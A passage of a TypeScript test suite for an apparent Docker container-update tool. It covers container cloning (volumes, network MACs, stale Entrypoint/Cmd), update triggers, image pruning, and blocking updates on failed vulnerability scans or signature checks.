      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Mounts).toEqual([
      {
        Type: 'volume',
        Source: 'e'.repeat(64),
        Target: '/data',
        ReadOnly: true,
        VolumeOptions: { NoCopy: true },
      },
      { Type: 'tmpfs', Target: '/tmp' },
    ]);
    expect(clone.HostConfig.Binds).toBeUndefined();
    expect(new Set(destinationsOf(clone.HostConfig)).size).toBe(2);
    // source inspect spec stays untouched for rollback reuse
    expect(hostConfig.Mounts[0]).not.toHaveProperty('Source');
  });

  test('should create HostConfig when the inspected spec has none and Config declares no volumes', () => {
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        Mounts: [{ Type: 'volume', Name: 'f'.repeat(64), Destination: '/data', RW: true }],
      },
      'test/test:2.0.0',
    );
    // no Config.Volumes means the daemon will not mint a new volume, so nothing to rebind
    expect(clone.HostConfig?.Binds).toBeUndefined();
  });

  test('should rebind a volume when the inspected spec has no HostConfig', () => {
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        Config: { Volumes: { '/data': {} } },
        Mounts: [{ Type: 'volume', Name: 'g'.repeat(64), Destination: '/data', RW: true }],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Binds).toEqual([`${'g'.repeat(64)}:/data`]);
  });

  test('should leave HostConfig alone when the container has no volume mounts', () => {
    const hostConfig = { Binds: ['/host/path:/bound'] };
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: hostConfig,
        Config: { Volumes: { '/data': {} } },
        Mounts: [{ Type: 'bind', Source: '/host/path', Destination: '/bound', RW: true }],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig).toBe(hostConfig);
  });

  test('should ignore volume mounts with a missing or empty destination', () => {
    const hostConfig = {};
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: hostConfig,
        Config: { Volumes: { '/data': {} } },
        Mounts: [
          { Type: 'volume', Name: 'j'.repeat(64), Destination: '', RW: true },
          { Type: 'volume', Name: 'k'.repeat(64), RW: true },
        ],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig).toBe(hostConfig);
  });

  test('should leave HostConfig alone when Mounts is not reported', () => {
    const hostConfig = {};
    const clone = docker.cloneContainer(
      { ...baseSpec, HostConfig: hostConfig, Config: { Volumes: { '/data': {} } } },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig).toBe(hostConfig);
  });

  test('should keep a root destination as "/" and skip non-string binds', () => {
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: { Binds: [42, 'myvol:/named'] },
        Config: { Volumes: { '/': {}, '/named': {} } },
        Mounts: [
          { Type: 'volume', Name: 'h'.repeat(64), Destination: '/', RW: true },
          { Type: 'volume', Name: 'myvol', Destination: '/named', RW: true },
        ],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Binds).toEqual([42, 'myvol:/named', `${'h'.repeat(64)}:/`]);
  });

  test('should keep a source-less volume mount as-is when no inspected volume matches its target', () => {
    const orphanMount = { Type: 'volume', Target: '/elsewhere' };
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: { Mounts: [orphanMount] },
        Config: { Volumes: { '/data': {} } },
        Mounts: [{ Type: 'volume', Name: 'i'.repeat(64), Destination: '/data', RW: true }],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig.Mounts).toEqual([orphanMount]);
    expect(clone.HostConfig.Binds).toEqual([`${'i'.repeat(64)}:/data`]);
  });

  test('should leave HostConfig alone when there are no anonymous volumes', () => {
    const hostConfig = { Binds: ['myvol:/named'] };
    const clone = docker.cloneContainer(
      {
        ...baseSpec,
        HostConfig: hostConfig,
        Config: { Volumes: { '/named': {} } },
        Mounts: [{ Type: 'volume', Name: 'myvol', Destination: '/named', RW: true }],
      },
      'test/test:2.0.0',
    );
    expect(clone.HostConfig).toBe(hostConfig);
  });
});

test('cloneContainer should drop stale image-inherited env and labels from the source image', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/drydock',
      Id: 'abc123',
      HostConfig: {},
      Config: {
        Env: ['DD_VERSION=1.5.0-rc.15', 'PATH=/usr/local/bin', 'PUID=1000'],
        Labels: {
          'dd.watch': 'true',
          'org.opencontainers.image.title': 'Drydock',
          'org.opencontainers.image.version': '1.5.0-rc.15',
        },
      },
      NetworkSettings: { Networks: {} },
    },
    'codeswhat/drydock:1.5.0-rc.17',
    {
      sourceImageConfig: {
        Env: ['DD_VERSION=1.5.0-rc.15', 'PATH=/usr/local/bin'],
        Labels: {
          'org.opencontainers.image.title': 'Drydock',
          'org.opencontainers.image.version': '1.5.0-rc.15',
        },
      },
      targetImageConfig: {
        Env: ['DD_VERSION=1.5.0-rc.17', 'PATH=/usr/local/bin'],
        Labels: {
          'org.opencontainers.image.title': 'Drydock',
          'org.opencontainers.image.version': '1.5.0-rc.17',
        },
      },
    },
  );

  expect(clone.Env).not.toContain('DD_VERSION=1.5.0-rc.15');
  expect(clone.Env).toContain('PATH=/usr/local/bin');
  expect(clone.Env).toContain('PUID=1000');
  expect(clone.Labels).not.toHaveProperty('org.opencontainers.image.version');
  expect(clone.Labels).toMatchObject({
    'dd.watch': 'true',
    'org.opencontainers.image.title': 'Drydock',
  });
});

test('clone should remove dynamic network endpoint fields and stale aliases', async () => {
  const clone = docker.cloneContainer(
    {
      Name: '/test',
      Id: '123456789abcdef',
      HostConfig: { NetworkMode: 'cloud_default' },
      Config: { configA: 'a' },
      NetworkSettings: {
        Networks: {
          cloud_default: {
            Aliases: ['123456789abc', 'nextcloud'],
            NetworkID: 'network-id',
            EndpointID: 'endpoint-id',
            Gateway: '172.18.0.1',
            IPAddress: '172.18.0.2',
            DriverOpts: { test: 'value' },
          },
        },
      },
    },
    'test/test:2.0.0',
  );

  expect(clone.NetworkingConfig.EndpointsConfig).toEqual({
    cloud_default: {
      Aliases: ['nextcloud'],
      DriverOpts: { test: 'value' },
    },
  });
});

test('cloneContainer should drop the auto-assigned endpoint MacAddress when Config.MacAddress is not set', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/macvlan-app',
      Id: 'abc123',
      HostConfig: { NetworkMode: 'macvlan_net' },
      Config: { configA: 'a' },
      NetworkSettings: {
        Networks: {
          macvlan_net: {
            IPAMConfig: { IPv4Address: '192.168.1.50' },
            MacAddress: '02:42:c0:a8:01:32',
          },
        },
      },
    },
    'test/test:2.0.0',
  );

  expect(clone.NetworkingConfig.EndpointsConfig.macvlan_net).not.toHaveProperty('MacAddress');
});

test('cloneContainer should pin explicit per-network MACs and never copy generated ones', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/macvlan-app',
      Id: 'abc123',
      HostConfig: { NetworkMode: 'internal' },
      Config: { configA: 'a' },
      NetworkSettings: {
        Networks: {
          internal: { MacAddress: '02:42:c0:a8:01:01' },
          macvlan_net: {
            IPAMConfig: { IPv4Address: '192.168.1.50' },
            MacAddress: '02:42:c0:a8:01:32',
          },
          generated: { MacAddress: '02:42:c0:a8:01:77' },
        },
      },
    },
    'test/test:2.0.0',
    {
      explicitEndpointMacAddresses: {
        macvlan_net: '02:42:ac:11:00:aa',
        missing: '02:42:ac:11:00:bb',
        empty: '',
      },
    },
  );

  const endpoints = clone.NetworkingConfig.EndpointsConfig;
  expect(endpoints.macvlan_net.MacAddress).toBe('02:42:ac:11:00:aa');
  expect(endpoints.macvlan_net.IPAMConfig).toEqual({ IPv4Address: '192.168.1.50' });
  expect(endpoints.internal).not.toHaveProperty('MacAddress');
  expect(endpoints.generated).not.toHaveProperty('MacAddress');
  expect(endpoints).not.toHaveProperty('missing');
  expect(clone).not.toHaveProperty('MacAddress');
});

test('createContainer should create every endpoint at once when a secondary network pins a MAC', async () => {
  const connect = vi.fn().mockResolvedValue(undefined);
  const getNetwork = vi.fn().mockReturnValue({ connect });
  const createContainer = vi.fn().mockResolvedValue({ start: () => Promise.resolve() });
  const containerToCreate = {
    name: 'container-name',
    HostConfig: { NetworkMode: 'cloud_default' },
    NetworkingConfig: {
      EndpointsConfig: {
        cloud_default: {},
        macvlan_net: { MacAddress: '02:42:ac:11:00:aa' },
      },
    },
  };

  await docker.createContainer(
    { createContainer, getNetwork },
    containerToCreate,
    'container-name',
    createMockLog('info', 'warn'),
  );

  expect(createContainer).toHaveBeenCalledWith(containerToCreate);
  expect(getNetwork).not.toHaveBeenCalled();
  expect(connect).not.toHaveBeenCalled();
});

test('recreateContainer should hand explicit MAC addresses to the clone', async () => {
  const cloneSpy = vi.spyOn(docker, 'cloneContainer').mockReturnValue({ name: 'c' } as any);
  vi.spyOn(docker.runtimeConfigManager, 'getCloneRuntimeConfigOptions').mockResolvedValue({
    defaultRuntime: 'runc',
  });
  vi.spyOn(docker, 'createContainer').mockResolvedValue({ start: vi.fn() } as any);
  const spec = { Name: '/c', Id: 'id', State: { Running: false } };

  await docker.recreateContainer({}, spec, 'img:1', { name: 'c' }, createMockLog('info', 'warn'), {
    net: '02:42:ac:11:00:aa',
  });

  expect(cloneSpy).toHaveBeenCalledWith(spec, 'img:1', {
    defaultRuntime: 'runc',
    explicitEndpointMacAddresses: { net: '02:42:ac:11:00:aa' },
  });
});

test('cloneContainer should forward the legacy container-wide Config.MacAddress to the endpoint config and retain the root field for API < 1.44 back-compat', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/macvlan-app',
      Id: 'abc123',
      HostConfig: { NetworkMode: 'macvlan_net' },
      Config: { configA: 'a', MacAddress: '02:42:c0:a8:01:99' },
      NetworkSettings: {
        Networks: {
          macvlan_net: {
            IPAMConfig: { IPv4Address: '192.168.1.50' },
            MacAddress: '02:42:c0:a8:01:32',
          },
        },
      },
    },
    'test/test:2.0.0',
  );

  expect(clone.NetworkingConfig.EndpointsConfig.macvlan_net.MacAddress).toBe('02:42:c0:a8:01:99');
  // Root MacAddress is intentionally retained (equal to the primary
  // endpoint's) when the MAC was explicitly configured, since moby's
  // handleMACAddressBC discards the EndpointsConfig MacAddress on daemons
  // older than API 1.44 when the root field is empty.
  expect(clone.MacAddress).toBe('02:42:c0:a8:01:99');
});

test('cloneContainer should only forward legacy Config.MacAddress to the primary network on a multi-network container, retaining the matching root field', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/macvlan-app',
      Id: 'abc123',
      HostConfig: { NetworkMode: 'macvlan_net' },
      Config: { configA: 'a', MacAddress: '02:42:c0:a8:01:99' },
      NetworkSettings: {
        Networks: {
          macvlan_net: { IPAMConfig: { IPv4Address: '192.168.1.50' } },
          bridge: { IPAMConfig: { IPv4Address: '172.17.0.2' } },
        },
      },
    },
    'test/test:2.0.0',
  );

  expect(clone.NetworkingConfig.EndpointsConfig.macvlan_net.MacAddress).toBe('02:42:c0:a8:01:99');
  expect(clone.NetworkingConfig.EndpointsConfig.bridge).not.toHaveProperty('MacAddress');
  expect(clone.MacAddress).toBe('02:42:c0:a8:01:99');
});

test('cloneContainer should attribute the legacy Config.MacAddress to "bridge" when NetworkMode is "default"', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/bridge-app',
      Id: 'abc123',
      HostConfig: { NetworkMode: 'default' },
      Config: { configA: 'a', MacAddress: '02:42:c0:a8:01:99' },
      NetworkSettings: {
        Networks: {
          'app-net': { IPAMConfig: { IPv4Address: '192.168.1.50' } },
          bridge: { IPAMConfig: { IPv4Address: '172.17.0.2' } },
        },
      },
    },
    'test/test:2.0.0',
  );

  expect(clone.NetworkingConfig.EndpointsConfig.bridge.MacAddress).toBe('02:42:c0:a8:01:99');
  expect(clone.NetworkingConfig.EndpointsConfig['app-net']).not.toHaveProperty('MacAddress');
  expect(clone.MacAddress).toBe('02:42:c0:a8:01:99');
});

test('cloneContainer should drop the auto-assigned endpoint MacAddress on every network of a multi-network container when Config.MacAddress is not set', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/macvlan-app',
      Id: 'abc123',
      HostConfig: { NetworkMode: 'macvlan_net' },
      Config: { configA: 'a' },
      NetworkSettings: {
        Networks: {
          macvlan_net: {
            IPAMConfig: { IPv4Address: '192.168.1.50' },
            MacAddress: '02:42:c0:a8:01:32',
          },
          bridge: {
            IPAMConfig: { IPv4Address: '172.17.0.2' },
            MacAddress: '02:42:ac:11:00:02',
          },
        },
      },
    },
    'test/test:2.0.0',
  );

  expect(clone.NetworkingConfig.EndpointsConfig.macvlan_net).not.toHaveProperty('MacAddress');
  expect(clone.NetworkingConfig.EndpointsConfig.bridge).not.toHaveProperty('MacAddress');
  expect(clone.MacAddress).toBeUndefined();
});

test('cloneContainer should remove Hostname and ExposedPorts when NetworkMode starts with container:', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/sidecar',
      Id: 'abc123',
      HostConfig: { NetworkMode: 'container:mainapp' },
      Config: {
        Hostname: 'sidecar-host',
        ExposedPorts: { '80/tcp': {} },
        configA: 'a',
      },
      NetworkSettings: { Networks: {} },
    },
    'test/test:2.0.0',
  );
  expect(clone.Hostname).toBeUndefined();
  expect(clone.ExposedPorts).toBeUndefined();
  expect(clone.HostConfig.NetworkMode).toBe('container:mainapp');
});

test('cloneContainer should handle missing NetworkSettings by using empty endpoint config', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/no-network',
      Id: 'abc123',
      HostConfig: {},
      Config: { configA: 'a' },
    },
    'test/test:2.0.0',
  );

  expect(clone.NetworkingConfig).toEqual({ EndpointsConfig: {} });
});

test('cloneContainer should drop stale Entrypoint and Cmd inherited from source image defaults', () => {
  const logContainer = createMockLog('info');
  const clone = docker.cloneContainer(
    {
      Name: '/hub_nginx_120',
      Id: 'abc123',
      HostConfig: {},
      Config: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      NetworkSettings: { Networks: {} },
    },
    'nginx:1.10-alpine',
    {
      sourceImageConfig: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      targetImageConfig: {
        Entrypoint: null,
        Cmd: ['nginx'],
      },
      runtimeFieldOrigins: {
        Entrypoint: 'inherited',
        Cmd: 'inherited',
      },
      logContainer,
    },
  );

  expect(clone.Entrypoint).toBeUndefined();
  expect(clone.Cmd).toBeUndefined();
  expect(clone.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');
  expect(clone.Labels['dd.runtime.cmd.origin']).toBe('inherited');
  expect(logContainer.info).toHaveBeenCalledWith(
    expect.stringContaining('Dropping stale Entrypoint'),
  );
  expect(logContainer.info).toHaveBeenCalledWith(expect.stringContaining('Dropping stale Cmd'));
});

test('cloneContainer should drop Cmd/Entrypoint when runtime origin is unknown but values match source image', () => {
  const logContainer = createMockLog('debug', 'info');
  const clone = docker.cloneContainer(
    {
      Name: '/hub_nginx_pinned',
      Id: 'abc123',
      HostConfig: {},
      Config: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      NetworkSettings: { Networks: {} },
    },
    'nginx:1.10-alpine',
    {
      sourceImageConfig: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      targetImageConfig: {
        Entrypoint: null,
        Cmd: ['nginx'],
      },
      runtimeFieldOrigins: {
        Entrypoint: 'unknown',
        Cmd: 'unknown',
      },
      logContainer,
    },
  );

  // UNKNOWN + matches source + source known → treat as inherited and drop
  expect(clone.Entrypoint).toBeUndefined();
  expect(clone.Cmd).toBeUndefined();
  expect(clone.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');
  expect(clone.Labels['dd.runtime.cmd.origin']).toBe('inherited');
  expect(logContainer.debug).toHaveBeenCalledWith(
    expect.stringContaining('Treating Entrypoint as inherited'),
  );
});

test('cloneContainer should drop both Entrypoint (inherited) and Cmd (unknown+matching-source) when source is known', () => {
  const logContainer = createMockLog('info', 'debug');
  const clone = docker.cloneContainer(
    {
      Name: '/hub_nginx_cmd_pin',
      Id: 'abc123',
      HostConfig: {},
      Config: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      NetworkSettings: { Networks: {} },
    },
    'nginx:1.10-alpine',
    {
      sourceImageConfig: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      targetImageConfig: {
        Entrypoint: null,
        Cmd: ['nginx'],
      },
      runtimeFieldOrigins: {
        Entrypoint: 'inherited',
        Cmd: 'unknown',
      },
      logContainer,
    },
  );

  expect(clone.Entrypoint).toBeUndefined();
  expect(clone.Cmd).toBeUndefined();
  expect(clone.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');
  expect(clone.Labels['dd.runtime.cmd.origin']).toBe('inherited');
  expect(logContainer.info).toHaveBeenCalledWith(
    expect.stringContaining('Dropping stale Entrypoint'),
  );
  expect(logContainer.info).toHaveBeenCalledWith(expect.stringContaining('Dropping stale Cmd'));
});

test('cloneContainer should drop both Entrypoint (unknown+matching-source) and Cmd (inherited) when source is known', () => {
  const logContainer = createMockLog('info', 'debug');
  const clone = docker.cloneContainer(
    {
      Name: '/hub_nginx_entrypoint_pin',
      Id: 'abc123',
      HostConfig: {},
      Config: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      NetworkSettings: { Networks: {} },
    },
    'nginx:1.10-alpine',
    {
      sourceImageConfig: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      targetImageConfig: {
        Entrypoint: null,
        Cmd: ['nginx'],
      },
      runtimeFieldOrigins: {
        Entrypoint: 'unknown',
        Cmd: 'inherited',
      },
      logContainer,
    },
  );

  expect(clone.Entrypoint).toBeUndefined();
  expect(clone.Cmd).toBeUndefined();
  expect(clone.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');
  expect(clone.Labels['dd.runtime.cmd.origin']).toBe('inherited');
  expect(logContainer.info).toHaveBeenCalledWith(
    expect.stringContaining('Dropping stale Entrypoint'),
  );
  expect(logContainer.info).toHaveBeenCalledWith(expect.stringContaining('Dropping stale Cmd'));
});

test('cloneContainer should preserve explicit Entrypoint/Cmd overrides', () => {
  const clone = docker.cloneContainer(
    {
      Name: '/hub_nginx_custom',
      Id: 'abc123',
      HostConfig: {},
      Config: {
        Entrypoint: ['/custom-entrypoint.sh'],
        Cmd: ['echo', 'healthy'],
      },
      NetworkSettings: { Networks: {} },
    },
    'nginx:1.10-alpine',
    {
      sourceImageConfig: {
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
      },
      targetImageConfig: {
        Entrypoint: null,
        Cmd: ['nginx'],
      },
    },
  );

  expect(clone.Entrypoint).toEqual(['/custom-entrypoint.sh']);
  expect(clone.Cmd).toEqual(['echo', 'healthy']);
});

// --- trigger ---

test('trigger should not throw when all is ok', async () => {
  await expect(
    docker.trigger({
      watcher: 'test',
      id: '123456789',
      name: 'container-name',
      Name: '/container-name',
      image: {
        name: 'test/test',
        registry: { name: 'hub', url: 'my-registry' },
        tag: { value: '1.0.0' },
      },
      updateKind: { remoteValue: '4.5.6' },
    }),
  ).resolves.toBeUndefined();
});

test('mustTrigger should reject containers renamed with -old unix timestamp suffix', () => {
  expect(
    docker.mustTrigger(createTriggerContainer({ name: 'container-name-old-1773933154786' })),
  ).toBe(false);
});

test('mustTrigger should allow containers without rollback suffix', () => {
  expect(docker.mustTrigger(createTriggerContainer({ name: 'my-container' }))).toBe(true);
});

test('trigger should not throw in dryrun mode', async () => {
  docker.configuration = { ...configurationValid, dryrun: true };
  docker.log = log;
  await expect(
    docker.trigger(createTriggerContainer({ name: 'test-container' })),
  ).resolves.toBeUndefined();
});

test('trigger should use waitContainerRemoved when AutoRemove is true', async () => {
  docker.configuration = { ...configurationValid, dryrun: false, prune: false };
  docker.log = log;
  const { waitSpy } = stubTriggerFlow({ running: true, autoRemove: true });

  await docker.trigger(createTriggerContainer());

  expect(waitSpy).toHaveBeenCalled();
});

test('trigger should prune old image by tag after non-dryrun update', async () => {
  docker.configuration = { ...configurationValid, dryrun: false, prune: true };
  docker.log = log;
  const { removeImageSpy } = stubTriggerFlow();

  await docker.trigger(createTriggerContainer());

  expect(removeImageSpy).toHaveBeenCalled();
});

test('trigger should prune old image by digest repo after non-dryrun update', async () => {
  docker.configuration = { ...configurationValid, dryrun: false, prune: true };
  docker.log = log;
  const { removeImageSpy } = stubTriggerFlow();

  await docker.trigger(
    createTriggerContainer({
      image: {
        name: 'test/test',
        registry: { name: 'hub', url: 'my-registry' },
        tag: { value: 'latest' },
        digest: { repo: 'sha256:olddigest' },
      },
      updateKind: { kind: 'digest', remoteValue: 'sha256:newdigest' },
    }),
  );

  expect(removeImageSpy).toHaveBeenCalled();
});

test('trigger should catch error when removing digest image fails', async () => {
  docker.configuration = { ...configurationValid, dryrun: false, prune: true };
  docker.log = log;
  stubTriggerFlow();
  const removeImageSpy = vi
    .spyOn(docker, 'removeImage')
    .mockRejectedValue(new Error('remove failed'));
  const warn = vi.fn();
  docker.log = {
    ...log,
    child: vi.fn(() => ({ info: vi.fn(), warn, debug: vi.fn(), error: vi.fn() })),
  };

  // The prune failure is swallowed: the update itself still completes.
  await expect(
    docker.trigger(
      createTriggerContainer({
        image: {
          name: 'test/test',
          registry: { name: 'hub', url: 'my-registry' },
          tag: { value: 'latest' },
          digest: { repo: 'sha256:olddigest' },
        },
        updateKind: { kind: 'digest', remoteValue: 'sha256:newdigest' },
      }),
    ),
  ).resolves.toBeUndefined();

  expect(removeImageSpy).toHaveBeenCalledTimes(1);
  expect(warn).toHaveBeenCalledWith('Unable to remove previous digest image (remove failed)');
});

test('trigger should not throw when container does not exist', async () => {
  docker.configuration = { ...configurationValid, dryrun: false };
  docker.log = log;
  vi.spyOn(docker, 'getCurrentContainer').mockResolvedValue(null);

  await expect(
    docker.trigger(createTriggerContainer({ name: 'test-container' })),
  ).resolves.toBeUndefined();
});

test('trigger should throw an explicit error when registry manager is unknown', async () => {
  await expect(
    docker.trigger(
      createTriggerContainer({
        image: {
          name: 'test/test',
          registry: { name: 'custom.local', url: '' },
          tag: { value: '1.0.0' },
        },
      }),
    ),
  ).rejects.toThrowError('Unsupported registry manager "custom.local"');
});

test('trigger should throw an explicit error when registry manager is misconfigured', async () => {
  const baseState = registryStore.getState();
  vi.spyOn(registryStore, 'getState').mockReturnValue({
    ...baseState,
    registry: {
      ...baseState.registry,
      hub: {
        getImageFullName: vi.fn(
          (image, tagOrDigest) => `${image.registry.url}/${image.name}:${tagOrDigest}`,
        ),
      },
    },
  } as any);

  await expect(docker.trigger(createTriggerContainer())).rejects.toThrowError(
    /Registry manager "hub" is misconfigured.*getAuthPull/,
  );
});

test('trigger should use anonymous registry mode when registry URL is provided', async () => {
  stubTriggerFlow({ running: true });
  const executeSelfUpdateSpy = vi.spyOn(docker, 'executeSelfUpdate').mockResolvedValue(false);
  const maybeNotifySelfUpdateSpy = vi
    .spyOn(docker, 'maybeNotifySelfUpdate')
    .mockResolvedValue(undefined);

  await expect(
    docker.trigger(
      createTriggerContainer({
        image: {
          name: 'drydock',
          registry: { name: 'custom.local', url: 'http://localhost:5000/v2' },
          tag: { value: 'good' },
        },
        updateKind: { kind: 'tag', remoteValue: 'bad' },
      }),
    ),
  ).resolves.toBeUndefined();

  expect(maybeNotifySelfUpdateSpy).toHaveBeenCalled();
  expect(executeSelfUpdateSpy).toHaveBeenCalled();
  const [contextArg] = executeSelfUpdateSpy.mock.calls[0];
  expect(contextArg.newImage).toMatch(/^localhost:5000\/drydock:bad@sha256:/);
  expect(contextArg.auth).toBeUndefined();
});

test('trigger should block update when security scan is blocked', async () => {
  mockGetSecurityConfiguration.mockReturnValue(createSecurityConfiguration());
  mockScanImageForVulnerabilities.mockResolvedValue(
    createSecurityScanResult({
      status: 'blocked',
      blockingCount: 2,
      summary: {
        unknown: 0,
        low: 0,
        medium: 0,
        high: 2,
        critical: 0,
      },
      vulnerabilities: [
        { id: 'CVE-1', severity: 'HIGH' },
        { id: 'CVE-2', severity: 'HIGH' },
      ],
    }),
  );
  stubTriggerFlow({ running: true });
  const executeContainerUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate');

  await expect(docker.trigger(createTriggerContainer())).rejects.toThrowError(
    'Security scan blocked update',
  );

  expect(mockScanImageForVulnerabilities).toHaveBeenCalled();
  // Scan now runs inside executeContainerUpdate (post-pull hook), so the executor IS entered
  expect(executeContainerUpdateSpy).toHaveBeenCalled();
});

test('trigger should block update when security scan errors', async () => {
  mockGetSecurityConfiguration.mockReturnValue(createSecurityConfiguration());
  mockScanImageForVulnerabilities.mockResolvedValue(
    createSecurityScanResult({
      status: 'error',
      error: 'Trivy command failed',
    }),
  );
  stubTriggerFlow({ running: true });

  await expect(docker.trigger(createTriggerContainer())).rejects.toThrowError(
    'Security scan failed: Trivy command failed',
  );
});

test('trigger should continue update when security scan passes', async () => {
  mockGetSecurityConfiguration.mockReturnValue(createSecurityConfiguration());
  mockScanImageForVulnerabilities.mockResolvedValue(createSecurityScanResult());
  stubTriggerFlow({ running: true });
  const executeContainerUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate');

  await expect(docker.trigger(createTriggerContainer())).resolves.toBeUndefined();

  expect(mockScanImageForVulnerabilities).toHaveBeenCalled();
  expect(executeContainerUpdateSpy).toHaveBeenCalled();
});

test('trigger should continue update when signature verification passes', async () => {
  mockGetSecurityConfiguration.mockReturnValue(
    createSecurityConfiguration({
      signature: {
        verify: true,
        cosign: {
          command: 'cosign',
          timeout: 60000,
          key: '',
          identity: '',
          issuer: '',
        },
      },
    }),
  );
  mockVerifyImageSignature.mockResolvedValue(createSignatureVerificationResult());
  mockScanImageForVulnerabilities.mockResolvedValue(createSecurityScanResult());
  stubTriggerFlow({ running: true });
  const executeContainerUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate');

  await expect(docker.trigger(createTriggerContainer())).resolves.toBeUndefined();

  expect(mockVerifyImageSignature).toHaveBeenCalled();
  expect(executeContainerUpdateSpy).toHaveBeenCalled();
});

test('trigger should block update when signature verification is unverified', async () => {
  mockGetSecurityConfiguration.mockReturnValue(
    createSecurityConfiguration({
      signature: {
        verify: true,
        cosign: {
          command: 'cosign',
          timeout: 60000,
          key: '',
          identity: '',
          issuer: '',
        },
      },
    }),
  );
  mockVerifyImageSignature.mockResolvedValue(
    createSignatureVerificationResult({
      status: 'unverified',
      signatures: 0,
      error: 'no matching signatures',
    }),
  );
  docker.configuration = { ...configurationValid, prune: true };
  const { pruneImagesSpy } = stubTriggerFlow({ running: true });
  const runPreUpdateHookSpy = vi.spyOn(docker, 'runPreUpdateHook');
  const insertContainerImageBackupSpy = vi.spyOn(docker, 'insertContainerImageBackup');

  await expect(docker.trigger(createTriggerContainer())).rejects.toThrowError(
    'Image signature verification failed',
  );

  expect(mockVerifyImageSignature).toHaveBeenCalled();
  // The block has to land before anything irreversible. Verification now runs
  // post-pull so it can check the pinned digest, so the ordering guarantee that
  // matters is that nothing with a side effect happened behind it.
  expect(runPreUpdateHookSpy).not.toHaveBeenCalled();
  expect(pruneImagesSpy).not.toHaveBeenCalled();
  expect(insertContainerImageBackupSpy).not.toHaveBeenCalled();
  expect(docker.cloneContainer).not.toHaveBeenCalled();
});

test('trigger should generate sbom when enabled', async () => {
  mockGetSecurityConfiguration.mockReturnValue(
    createSecurityConfiguration({
      sbom: {
        enabled: true,
        formats: ['spdx-json', 'cyclonedx-json'],
      },
    }),
  );
  mockScanImageForVulnerabilities.mockResolvedValue(createSecurityScanResult());
  mockGenerateImageSbom.mockResolvedValue(
    createSbomResult({
      formats: ['spdx-json', 'cyclonedx-json'],
      documents: {
        'spdx-json': { SPDXID: 'SPDXRef-DOCUMENT' },
        'cyclonedx-json': { bomFormat: 'CycloneDX' },
      },
    }),
  );
  stubTriggerFlow({ running: true });

  await expect(docker.trigger(createTriggerContainer())).resolves.toBeUndefined();

  expect(mockGenerateImageSbom).toHaveBeenCalledWith(
    expect.objectContaining({
      formats: ['spdx-json', 'cyclonedx-json'],
    }),
  );
});

test('trigger should continue update when sbom generation fails', async () => {
  mockGetSecurityConfiguration.mockReturnValue(
    createSecurityConfiguration({
      sbom: {
        enabled: true,
        formats: ['spdx-json'],
      },
    }),
  );
  mockScanImageForVulnerabilities.mockResolvedValue(createSecurityScanResult());
  mockGenerateImageSbom.mockResolvedValue(
    createSbomResult({
      status: 'error',
      documents: {},
      error: 'trivy unavailable',
    }),
  );
  stubTriggerFlow({ running: true });
  const executeContainerUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate');

  await expect(docker.trigger(createTriggerContainer())).resolves.toBeUndefined();

  expect(mockGenerateImageSbom).toHaveBeenCalled();
  expect(executeContainerUpdateSpy).toHaveBeenCalled();
});

test('trigger should use fallback message when signature verification fails without error', async () => {
  mockGetSecurityConfiguration.mockReturnValue(
    createSecurityConfiguration({
      signature: {
        verify: true,
        cosign: { command: 'cosign', timeout: 60000, key: '', identity: '', issuer: '' },
      },
    }),
  );
  mockVerifyImageSignature.mockResolvedValue(
    createSignatureVerificationResult({ status: 'unverified', signatures: 0, error: '' }),
  );
  stubTriggerFlow({ running: true });

  await expect(docker.trigger(createTriggerContainer())).rejects.toThrowError(
    'Image signature verification failed: no valid signatures found',
  );
});

test('trigger should use security-signature-failed action when signature status is error', async () => {
  mockGetSecurityConfiguration.mockReturnValue(
    createSecurityConfiguration({
      signature: {
        verify: true,
        cosign: { command: 'cosign', timeout: 60000, key: '', identity: '', issuer: '' },
      },
    }),
  );
  mockVerifyImageSignature.mockResolvedValue(
    createSignatureVerificationResult({ status: 'error', signatures: 0, error: 'cosign crashed' }),
  );
  stubTriggerFlow({ running: true });

